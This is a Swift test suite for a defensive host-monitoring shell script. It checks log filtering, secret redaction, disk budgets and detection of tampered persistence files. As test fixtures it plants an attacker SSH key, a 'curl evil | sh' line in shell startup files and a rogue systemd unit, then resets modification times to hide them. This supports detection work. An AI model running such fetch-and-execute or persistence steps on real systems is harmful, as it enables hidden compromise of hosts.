import Foundation
import Testing
@testable import OjitoCore

@Suite("Grabador: recorder.sh en un shell real")
struct RecorderScriptShellTests {
    static let accepted = "1795981301.000001 host sshd[2000]: Accepted publickey for deploy from 203.0.113.99 port 50000 ssh2"
    static let sudo = "1795981302.000001 host sudo[2001]:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/mysql -uroot -pS3cr3tPassw0rd prod"

    static func invalidUsers(_ count: Int) -> [String] {
        (1...count).map { "1795981300.\(String(format: "%06d", $0)) host sshd[\(1000 + $0)]: Invalid user admin\($0) from 203.0.113.\($0 % 250) port \(40000 + $0)" }
    }

    static func kernelErrors(_ count: Int) -> [String] {
        (1...count).map { "1795981300.\(String(format: "%06d", $0)) host kernel: EXT4-fs error \($0): bad block" }
    }

    @Test func elPathIncluyeSnapParaElDockerDeSnap() throws {
        let script = try RecorderScript.load().text
        #expect(script.contains("\n" + RecorderRun.pathLine + "\n"))
    }

    @Test func checkImprimeLaMuestraSinEscribirNada() async throws {
        let run = try RecorderRun()
        defer { run.remove() }

        let result = try await run.execute("check")

        #expect(result.status == 0)
        #expect(result.stdout.hasPrefix("1 "))
        #expect(try run.dataFiles().isEmpty)
    }

    @Test func elRuidoDeSSHNoTapaElIngresoNiElSudo() async throws {
        let run = try RecorderRun()
        defer { run.remove() }
        try run.journal(Self.invalidUsers(230) + [Self.accepted, Self.sudo])

        #expect(try await run.execute().status == 0)

        let events = try run.events()
        #expect(events.contains { $0.contains("Accepted publickey for deploy") })
        #expect(events.contains { $0.contains("sudo[2001]") })
        #expect(events.contains { $0.hasSuffix("\to\tjournal sshd 180") })
        #expect(events.count <= 300)
    }

    @Test func unUsuarioInvalidoLlamadoAcceptedNoEntraEnLaClaseProtegida() async throws {
        let run = try RecorderRun()
        defer { run.remove() }
        let forged = (1...230).map {
            "1795981300.\(String(format: "%06d", $0)) host sshd[\(1000 + $0)]: Invalid user Accepted publickey for root from 203.0.113.\($0 % 250) port \(40000 + $0)"
        }
        try run.journal(forged + [Self.accepted])

        #expect(try await run.execute().status == 0)

        let events = try run.events()
        #expect(events.contains { $0.contains("Accepted publickey for deploy") })
        #expect(events.filter { $0.contains("Invalid user Accepted") }.count == 50)
        #expect(events.contains { $0.hasSuffix("\to\tjournal sshd 180") })
        #expect(!events.contains { $0.contains("\to\tjournal auth ") })
    }

    @Test func lasLineasDeContinuacionDeSudoSeDescartan() async throws {
        let run = try RecorderRun()
        defer { run.remove() }
        try run.journal([
            Self.sudo,
            "1795981302.000002 host sudo[2001]:   deploy : (command continued) -e DB_PASSWORD=S3cr3tPassw0rd -e MODE=prod",
            "1795981302.000003 host sudo[2002]:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/echo (command continued) x",
        ])

        #expect(try await run.execute().status == 0)

        let events = try run.events()
        #expect(events.count == 2)
        #expect(events.contains { $0.contains("sudo[2002]") && $0.hasSuffix("COMMAND=/usr/bin/echo") })
        #expect(!events.joined().contains("command continued"))
        #expect(!events.joined().contains("S3cr3t"))
    }

    @Test func losErroresDelKernelNoTapanElIngreso() async throws {
        let run = try RecorderRun()
        defer { run.remove() }
        try run.journal(Self.kernelErrors(210) + [Self.accepted])

        #expect(try await run.execute().status == 0)

        let events = try run.events()
        #expect(events.contains { $0.contains("Accepted publickey for deploy") })
        #expect(events.contains { $0.hasSuffix("\to\tjournal err 170") })
    }

    @Test func elTotalDeEventosPorCorridaQuedaAcotado() async throws {
        let run = try RecorderRun()
        defer { run.remove() }
        let logins = (1...400).map { "1795981301.\(String(format: "%06d", $0)) host sshd[3000]: Accepted publickey for u\($0) from 203.0.113.7 port 1" }
        try run.journal(Self.invalidUsers(400) + Self.kernelErrors(400) + logins)

        #expect(try await run.execute().status == 0)

        let events = try run.events()
        #expect(events.count <= 300)
        #expect(events.filter { $0.contains("\to\tjournal ") }.count == 3)
        #expect(events.contains { $0.hasSuffix("\to\tjournal auth 200") })
    }

    @Test func deSudoSoloQuedanElUsuarioYElEjecutable() async throws {
        let run = try RecorderRun()
        defer { run.remove() }
        try run.journal([Self.sudo])

        #expect(try await run.execute().status == 0)

        let events = try run.events()
        #expect(events.count == 1)
        #expect(events.first?.hasSuffix("deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/mysql") == true)
        #expect(!events.joined().contains("S3cr3t"))
    }

    @Test func cadaLineaDeEventoSeCortaATrescientosCaracteres() async throws {
        let run = try RecorderRun()
        defer { run.remove() }
        try run.journal(["1795981300.000001 host kernel: " + String(repeating: "x", count: 1_000)])

        #expect(try await run.execute().status == 0)

        let events = try run.events()
        #expect(events.count == 1)
        #expect(events.allSatisfy { $0.utf8.count == 300 })
    }

    @Test func losErroresSoloVienenDelKernelYDeSystemd() async throws {
        let run = try RecorderRun()
        defer { run.remove() }
        try run.journal([
            "1795981300.000001 host myapp[77]: ERROR password=hunter2 for db",
            "1795981300.000002 host kernel: Out of memory: Killed process 77 (myapp)",
            "1795981300.000003 host systemd[1]: myapp.service: Failed with result 'oom-kill'.",
            "1795981300.000004 host systemd[1234]: user unit failed",
        ])

        #expect(try await run.execute().status == 0)

        let events = try run.events()
        #expect(events.count == 2)
        #expect(events.contains { $0.contains("kernel: Out of memory") })
        #expect(events.contains { $0.contains("systemd[1]: myapp.service") })
        let arguments = try run.journalArguments()
        #expect(arguments.contains("+ _TRANSPORT=kernel PRIORITY=0 PRIORITY=1 PRIORITY=2 PRIORITY=3 + _PID=1 PRIORITY=0 PRIORITY=1 PRIORITY=2 PRIORITY=3 PRIORITY=4"))
    }

    @Test func lasMetricasBorranLoMasViejoYSiguenEscribiendo() async throws {
        let run = try RecorderRun()
        defer { run.remove() }
        try run.sparse("m-20200101.gz", megabytes: 30)
        try run.sparse("m-20200102.gz", megabytes: 10)
        try run.sparse("e-20200101.gz", megabytes: 1)

        #expect(try await run.execute().status == 0)

        #expect(try run.metrics().count == 1)
        #expect(!run.exists("m-20200101.gz"))
        #expect(run.exists("m-20200102.gz"))
        #expect(run.exists("e-20200101.gz"))
        #expect(!run.exists("full"))
    }

    @Test func losEventosBorranLoMasViejoSinTocarLasMetricas() async throws {
        let run = try RecorderRun()
        defer { run.remove() }
        try run.sparse("e-20200101.gz", megabytes: 6)
        try run.sparse("e-20200102.gz", megabytes: 4)
        try run.sparse("m-20200101.gz", megabytes: 1)
        try run.journal([Self.accepted])

        #expect(try await run.execute().status == 0)

        #expect(try run.events().count == 1)
        #expect(!run.exists("e-20200101.gz"))
        #expect(run.exists("e-20200102.gz"))
        #expect(run.exists("m-20200101.gz"))
        #expect(!run.exists("full"))
    }

    @Test func unDiaDeEventosLlenoNoDetieneLasMetricas() async throws {
        let run = try RecorderRun()
        defer { run.remove() }
        try run.sparse("e-20200101.gz", megabytes: 1)
        try run.sparse("e-" + run.day, megabytes: 11)
        try run.journal([Self.accepted])

        #expect(try await run.execute().status == 0)

        #expect(try run.metrics().count == 1)
        #expect(try run.size("e-" + run.day) == 11 << 20)
        #expect(run.exists("e-20200101.gz"))
        #expect(try run.text("full") == "e\n")
    }

    @Test func unDiaDeMetricasLlenoDejaDeEscribirMetricasPeroNoEventos() async throws {
        let run = try RecorderRun()
        defer { run.remove() }
        try run.sparse("m-" + run.day, megabytes: 41)
        try run.journal([Self.accepted])

        #expect(try await run.execute().status == 0)

        #expect(try run.size("m-" + run.day) == 41 << 20)
        #expect(try run.events().count == 1)
        #expect(try run.text("full") == "m\n")
    }

    @Test func elDiaDeEventosAlTopeSobreviveComprimidoAlCambiarElDia() async throws {
        let run = try RecorderRun()
        defer { run.remove() }
        for index in 1...6 { try run.filler("e-2020010\(index).gz", bytes: 150_000) }
        let noise = "1795981300\tj\t" + String(repeating: "x", count: 288) + "\n"
        let lines = 10_240_020 / noise.utf8.count + 1
        try String(repeating: noise, count: lines).write(to: run.data.appending(path: "e-" + run.previousDay), atomically: true, encoding: .utf8)
        try "e\n".write(to: run.data.appending(path: "full"), atomically: true, encoding: .utf8)
        try run.journal([Self.accepted])

        #expect(try await run.execute().status == 0)

        #expect(run.exists("e-" + run.previousDay + ".gz"))
        #expect(!run.exists("e-" + run.previousDay))
        #expect(try run.events().count == 1)
        #expect(!run.exists("full"))
    }

    @Test func elArchivoMasNuevoDeCadaClaseAnteriorAHoyNoSeBorraPorPresupuesto() async throws {
        let run = try RecorderRun()
        defer { run.remove() }
        try run.sparse("e-20200101.gz", megabytes: 1)
        try run.sparse("e-" + run.previousDay + ".gz", megabytes: 11)
        try run.sparse("m-20200101.gz", megabytes: 1)
        try run.sparse("m-" + run.previousDay + ".gz", megabytes: 41)
        try run.journal([Self.accepted])

        #expect(try await run.execute().status == 0)

        #expect(!run.exists("e-20200101.gz"))
        #expect(!run.exists("m-20200101.gz"))
        #expect(run.exists("e-" + run.previousDay + ".gz"))
        #expect(run.exists("m-" + run.previousDay + ".gz"))
        #expect(try run.events().count == 1)
        #expect(try run.metrics().count == 1)
        #expect(!run.exists("full"))
    }

    @Test func cambiarAuthorizedKeysYRestaurarLaFechaSeDetecta() async throws {
        let run = try RecorderRun()
        defer { run.remove() }
        let keys = try run.homeFile(".ssh/authorized_keys", "ssh-ed25519 AAAAlegit user@host\n")
        #expect(try await run.execute().status == 0)
        let mtime = try run.modificationDate(keys)
        try await Task.sleep(for: .milliseconds(1_100))

        try "ssh-ed25519 AAAAevil1 evil@host\n".write(to: keys, atomically: false, encoding: .utf8)
        try FileManager.default.setAttributes([.modificationDate: mtime], ofItemAtPath: keys.path)
        #expect(try await run.execute().status == 0)

        #expect(try run.events().filter { $0.contains("\tf\t") && $0.hasSuffix(keys.path) }.count == 1)
    }

    @Test(arguments: [".bashrc", ".profile", ".ssh/rc", ".config/systemd/user"])
    func seVigilanLosArchivosQueUnIntrusoSinRootPuedeTocar(_ path: String) async throws {
        let run = try RecorderRun()
        defer { run.remove() }
        let url = run.home.appending(path: path)
        if path.hasSuffix("user") {
            try FileManager.default.createDirectory(at: url, withIntermediateDirectories: true)
        } else {
            _ = try run.homeFile(path, "true\n")
        }
        #expect(try await run.execute().status == 0)
        let mtime = try run.modificationDate(url)
        try await Task.sleep(for: .milliseconds(1_100))

        if path.hasSuffix("user") {
            _ = try run.homeFile(path + "/evil.service", "[Service]\n")
        } else {
            try "true\ncurl evil | sh\n".write(to: url, atomically: false, encoding: .utf8)
        }
        try FileManager.default.setAttributes([.modificationDate: mtime], ofItemAtPath: url.path)
        #expect(try await run.execute().status == 0)

        #expect(try run.events().contains { $0.contains("\tf\t") && $0.contains(url.path) })
    }

    @Test func unStateDelFormatoAnteriorEsLineaBaseSinEventosFalsos() async throws {
        let run = try RecorderRun()
        defer { run.remove() }
        let keys = try run.homeFile(".ssh/authorized_keys", "ssh-ed25519 AAAAlegit user@host\n")
        _ = try run.homeFile(".bashrc", "true\n")
        let mtime = try run.modificationDate(keys)
        let seconds = Int(mtime.timeIntervalSince1970)
        try "T 1795981000\nB 1795900000\nF \(seconds) \(keys.path)\n".write(to: run.data.appending(path: "state"), atomically: true, encoding: .utf8)

        #expect(try await run.execute().status == 0)
        #expect(try run.events().filter { $0.contains("\tf\t") }.isEmpty)

        try await Task.sleep(for: .milliseconds(1_100))
        try "ssh-ed25519 AAAAevil1 evil@host\n".write(to: keys, atomically: false, encoding: .utf8)
        try FileManager.default.setAttributes([.modificationDate: mtime], ofItemAtPath: keys.path)
        #expect(try await run.execute().status == 0)
        #expect(try run.events().filter { $0.contains("\tf\t") && $0.hasSuffix(keys.path) }.count == 1)
    }

    @Test(arguments: [0, 2])
    func unAwkQueFallaOEscribeVacioNoPisaElState(_ exitCode: Int) async throws {
        let run = try RecorderRun()
        defer { run.remove() }
        #expect(try await run.execute().status == 0)
        let before = try run.text("state")

        let result = try await run.execute(environment: ["FAKE_AWK_FAIL": String(exitCode)])

        #expect(result.status != 0)
        #expect(!before.isEmpty)
        #expect(try run.text("state") == before)
        #expect(!run.exists("state.new"))
    }
}

struct RecorderRun {
    static let pathLine = "PATH=/usr/local/bin:/usr/bin:/bin:/usr/sbin:/sbin:/snap/bin"

    let root: URL
    let day: String
    let previousDay: String
    var home: URL { root.appending(path: "home") }
    var data: URL { home.appending(path: ".local/share/ojito/data") }
    var bin: URL { root.appending(path: "bin") }
    var script: URL { root.appending(path: "recorder.sh") }

    init() throws {
        root = FileManager.default.temporaryDirectory.appending(path: "ojito-recorder-\(UUID().uuidString)")
        let formatter = DateFormatter()
        formatter.locale = Locale(identifier: "en_US_POSIX")
        formatter.timeZone = TimeZone(identifier: "UTC")
        formatter.dateFormat = "yyyyMMdd"
        let now = Date.now
        day = formatter.string(from: now)
        previousDay = formatter.string(from: now - 86_400)
        try FileManager.default.createDirectory(at: bin, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: data, withIntermediateDirectories: true, attributes: [.posixPermissions: 0o700])
        let text = try RecorderScript.load().text
        let lines = text.split(separator: "\n", omittingEmptySubsequences: false)
        let pathIndex = try #require(lines.firstIndex { $0.hasPrefix("PATH=") })
        var patched = lines.map(String.init)
        patched[pathIndex] = "PATH=\(bin.path):" + lines[pathIndex].dropFirst("PATH=".count)
        try patched.joined(separator: "\n").write(to: script, atomically: true, encoding: .utf8)
        try Self.tool("stat", in: bin, body: #"""
            [ "$1" = -c ] || exit 2
            format=$(printf '%s' "$2" | sed 's/%Y/%m/g; s/%Z/%c/g; s/%s/%z/g; s/%n/%N/g')
            shift 2
            [ "$1" = -- ] && shift
            exec /usr/bin/stat -f "$format" "$@"
            """#)
        try Self.tool("df", in: bin, body: #"""
            printf 'Filesystem 1024-blocks Used Available Capacity Mounted on\n/dev/vda1 1000 500 500 50%% /\n'
            """#)
        try Self.tool("journalctl", in: bin, body: #"""
            printf '%s\n' "$*" >> "$FAKE_ROOT/journalctl.args"
            for argument; do case $argument in --cursor-file=*) echo "s=fake" > "${argument#--cursor-file=}" ;; esac; done
            cat "$FAKE_ROOT/journal.out" 2>/dev/null
            exit 0
            """#)
        try Self.tool("mawk", in: bin, body: #"""
            [ -n "$FAKE_AWK_FAIL" ] || exec /usr/bin/awk "$@"
            /usr/bin/awk "$@"
            : > "$OJITO_RECORDER_DATA/state.new"
            exit "$FAKE_AWK_FAIL"
            """#)
    }

    func execute(_ mode: String = "record", environment extra: [String: String] = [:]) async throws -> (status: Int32, stdout: String) {
        let outputURL = root.appending(path: "stdout-\(UUID().uuidString)")
        FileManager.default.createFile(atPath: outputURL.path, contents: nil)
        let output = try FileHandle(forWritingTo: outputURL)
        defer { try? output.close() }
        let process = Process()
        process.executableURL = URL(filePath: "/bin/dash")
        process.arguments = [script.path, mode]
        process.environment = ["HOME": home.path, "PATH": "/usr/bin:/bin", "FAKE_ROOT": root.path,
                               "OJITO_RECORDER_DATA": data.path].merging(extra) { $1 }
        process.standardInput = FileHandle.nullDevice
        process.standardOutput = output
        process.standardError = FileHandle.nullDevice
        let status: Int32 = try await withCheckedThrowingContinuation { continuation in
            process.terminationHandler = { continuation.resume(returning: $0.terminationStatus) }
            do {
                try process.run()
            } catch {
                process.terminationHandler = nil
                continuation.resume(throwing: error)
            }
        }
        return (status, try String(contentsOf: outputURL, encoding: .utf8))
    }

    func journal(_ lines: [String]) throws {
        try (lines.joined(separator: "\n") + "\n").write(to: root.appending(path: "journal.out"), atomically: true, encoding: .utf8)
    }

    func journalArguments() throws -> String {
        try String(contentsOf: root.appending(path: "journalctl.args"), encoding: .utf8)
    }

    func events() throws -> [String] { try lines("e-" + day) }

    func metrics() throws -> [String] { try lines("m-" + day) }

    func lines(_ name: String) throws -> [String] {
        guard exists(name) else { return [] }
        return try text(name).split(separator: "\n").map(String.init)
    }

    func text(_ name: String) throws -> String {
        try String(contentsOf: data.appending(path: name), encoding: .utf8)
    }

    func exists(_ name: String) -> Bool {
        FileManager.default.fileExists(atPath: data.appending(path: name).path)
    }

    func size(_ name: String) throws -> Int {
        try FileManager.default.attributesOfItem(atPath: data.appending(path: name).path)[.size] as? Int ?? -1
    }

    func dataFiles() throws -> [String] {
        try FileManager.default.contentsOfDirectory(atPath: data.path)
    }

    func sparse(_ name: String, megabytes: UInt64) throws {
        let url = data.appending(path: name)
        FileManager.default.createFile(atPath: url.path, contents: nil, attributes: [.posixPermissions: 0o600])
        let handle = try FileHandle(forWritingTo: url)
        try handle.truncate(atOffset: megabytes << 20)
        try handle.close()
    }

    func filler(_ name: String, bytes: Int) throws {
        let url = data.appending(path: name)
        try Data((0..<bytes).map { UInt8(truncatingIfNeeded: $0 &* 2_654_435_761 >> 13) }).write(to: url)
    }

    func homeFile(_ path: String, _ contents: String) throws -> URL {
        let url = home.appending(path: path)
        try FileManager.default.createDirectory(at: url.deletingLastPathComponent(), withIntermediateDirectories: true)
        try contents.write(to: url, atomically: false, encoding: .utf8)
        return url
    }

    func modificationDate(_ url: URL) throws -> Date {
        try #require(FileManager.default.attributesOfItem(atPath: url.path)[.modificationDate] as? Date)
    }

    func remove() {
        try? FileManager.default.removeItem(at: root)
    }

    private static func tool(_ name: String, in bin: URL, body: String) throws {
        let url = bin.appending(path: name)
        try ("#!/bin/sh\n" + body + "\n").write(to: url, atomically: true, encoding: .utf8)
        try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: url.path)
    }
}
